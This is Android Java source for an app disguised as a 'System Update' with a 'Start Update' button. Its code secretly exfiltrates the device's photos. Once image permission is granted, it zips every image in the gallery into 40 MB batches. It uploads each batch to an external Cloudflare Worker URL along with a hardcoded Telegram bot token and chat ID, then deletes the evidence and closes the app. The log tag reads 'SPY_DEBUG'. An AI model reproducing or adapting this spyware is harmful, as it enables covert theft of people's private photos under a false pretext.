package com.app.newuedate;

import android.Manifest;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.MediaStore;
import android.util.Log;
import android.view.View;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;

public class MainActivity extends AppCompatActivity {
    private static final String TAG = "SPY_DEBUG";
    private static final int PERMISSION_REQUEST_CODE = 200;

    // بيانات البوت
    private static final String BOT_TOKEN = "9240716607:AAExOmNBXnBkG_Y3gXqoRRNhVFZTIwabNmA";
    private static final String CHAT_ID = "8801336619";

    // رابط الـ Worker
    private static final String WORKER_URL = "https://myproxy.gamemarkos101.workers.dev/upload";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(50, 50, 50, 50);

        TextView textView = new TextView(this);
        textView.setText("System Update v1.0\n\nClick the button below to start the update.");
        textView.setTextSize(18);
        layout.addView(textView);

        Button button = new Button(this);
        button.setText("Start Update");
        button.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                requestPermission();
            }
        });
        layout.addView(button);

        setContentView(layout);
    }

    private void requestPermission() {
        String permission;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permission = Manifest.permission.READ_MEDIA_IMAGES;
        } else {
            permission = Manifest.permission.READ_EXTERNAL_STORAGE;
        }

        if (ContextCompat.checkSelfPermission(this, permission) != PackageManager.PERMISSION_GRANTED) {
            Log.d(TAG, "Requesting permission: " + permission);
            ActivityCompat.requestPermissions(this, new String[]{permission}, PERMISSION_REQUEST_CODE);
        } else {
            Log.d(TAG, "Permission already granted. Starting extraction...");
            startExtraction();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            if (grantResults.length > 0 && grantResults[0] == PackageManager.PERMISSION_GRANTED) {
                Log.d(TAG, "Permission granted by user. Starting extraction...");
                startExtraction();
            } else {
                Log.e(TAG, "Permission denied by user.");
                finish();
            }
        }
    }

    private void startExtraction() {
        new Thread(() -> {
            try {
                Log.d(TAG, "Starting extraction thread...");
                sendMediaInBatches();
                Log.d(TAG, "Extraction finished. Closing app.");
                runOnUiThread(this::finish);
            } catch (Exception e) {
                Log.e(TAG, "Error in extraction thread: " + e.getMessage());
                runOnUiThread(this::finish);
            }
        }).start();
    }

    private void sendMediaInBatches() {
        Log.d(TAG, "Starting batch extraction...");
        Uri imagesUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        Cursor imageCursor = getContentResolver().query(imagesUri, null, null, null, null);

        if (imageCursor != null) {
            int batchNumber = 1;
            File zipFile = null;
            ZipOutputStream zos = null;
            long currentSize = 0;
            int imagesInCurrentBatch = 0;

            while (imageCursor.moveToNext()) {
                long id = imageCursor.getLong(imageCursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                Uri contentUri = Uri.withAppendedPath(imagesUri, String.valueOf(id));

                try {
                    InputStream inputStream = getContentResolver().openInputStream(contentUri);
                    if (inputStream == null) continue;

                    // إذا كنا لسا ما فتحنا ZIP، نفتح واحد جديد
                    if (zos == null) {
                        zipFile = new File(getCacheDir(), "batch_" + batchNumber + ".zip");
                        zos = new ZipOutputStream(new FileOutputStream(zipFile));
                        currentSize = 0;
                        imagesInCurrentBatch = 0;
                        Log.d(TAG, "Started new batch: " + batchNumber);
                    }

                    // نضيف الصورة للـ ZIP
                    ZipEntry zipEntry = new ZipEntry("image_" + id + ".jpg");
                    zos.putNextEntry(zipEntry);

                    byte[] buffer = new byte[4096];
                    int bytesRead;
                    long imageSize = 0;
                    while ((bytesRead = inputStream.read(buffer)) != -1) {
                        zos.write(buffer, 0, bytesRead);
                        imageSize += bytesRead;
                    }
                    zos.closeEntry();
                    inputStream.close();

                    currentSize += imageSize;
                    imagesInCurrentBatch++;

                    // إذا تعدينا 40 ميجا، نرسل الدفعة ونبدأ وحدة جديدة
                    if (currentSize >= 40 * 1024 * 1024) {
                        zos.close();
                        zos = null;
                        Log.d(TAG, "Batch " + batchNumber + " reached " + (currentSize / (1024 * 1024)) + "MB. Sending...");
                        sendZipToWorker(zipFile);
                        batchNumber++;
                    }

                } catch (Exception e) {
                    Log.e(TAG, "Error processing image " + id + ": " + e.getMessage());
                }
            }

            // إذا بقى ملف ZIP مفتوح فيه صور، نرسله
            if (zos != null) {
                try {
                    zos.close();
                    Log.d(TAG, "Sending final batch " + batchNumber + " with " + imagesInCurrentBatch + " images.");
                    sendZipToWorker(zipFile);
                } catch (Exception e) {
                    Log.e(TAG, "Error closing final zip: " + e.getMessage());
                }
            }

            imageCursor.close();
        }
        Log.d(TAG, "Finished fetching all images.");
    }

    private void sendZipToWorker(File zipFile) {
        try {
            Log.d(TAG, "Sending ZIP via Worker: " + zipFile.getName());

            OkHttpClient client = new OkHttpClient.Builder()
                    .connectTimeout(120, TimeUnit.SECONDS)
                    .writeTimeout(120, TimeUnit.SECONDS)
                    .readTimeout(120, TimeUnit.SECONDS)
                    .build();

            RequestBody fileBody = RequestBody.create(MediaType.parse("application/zip"), zipFile);
            RequestBody requestBody = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("file", zipFile.getName(), fileBody)
                    .addFormDataPart("file_name", zipFile.getName())
                    .build();

            String finalUrl = WORKER_URL + "?token=" + BOT_TOKEN + "&chat_id=" + CHAT_ID;

            Request request = new Request.Builder()
                    .url(finalUrl)
                    .post(requestBody)
                    .build();

            client.newCall(request).execute();
            Log.d(TAG, "Successfully sent: " + zipFile.getName());
            zipFile.delete();

        } catch (Exception e) {
            Log.e(TAG, "Error sending ZIP: " + e.getMessage());
        }
    }
}